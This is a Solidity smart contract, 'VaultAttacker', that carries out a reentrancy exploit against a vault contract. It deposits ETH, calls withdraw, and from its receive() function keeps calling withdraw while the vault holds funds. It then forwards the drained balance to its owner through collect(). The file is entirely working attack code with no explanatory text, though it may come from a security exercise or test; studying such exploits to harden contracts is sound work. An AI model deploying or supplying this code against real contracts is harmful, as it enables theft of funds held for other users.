
 // SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVulnerableVault {
    function deposit() external payable;
    function withdraw() external;
}

contract VaultAttacker {
    IVulnerableVault public vault;
    address public owner;
    uint256 public attackAmount;

    constructor(address _vault) {
        vault = IVulnerableVault(_vault);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.sender == owner, "Not owner");
        require(msg.value > 0, "Send ETH");

        attackAmount = msg.value;

        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= attackAmount) {
            vault.withdraw();
        }
    }

    function collect() external {
        require(msg.sender == owner, "Not owner");
        payable(owner).transfer(address(this).balance);
    }
}
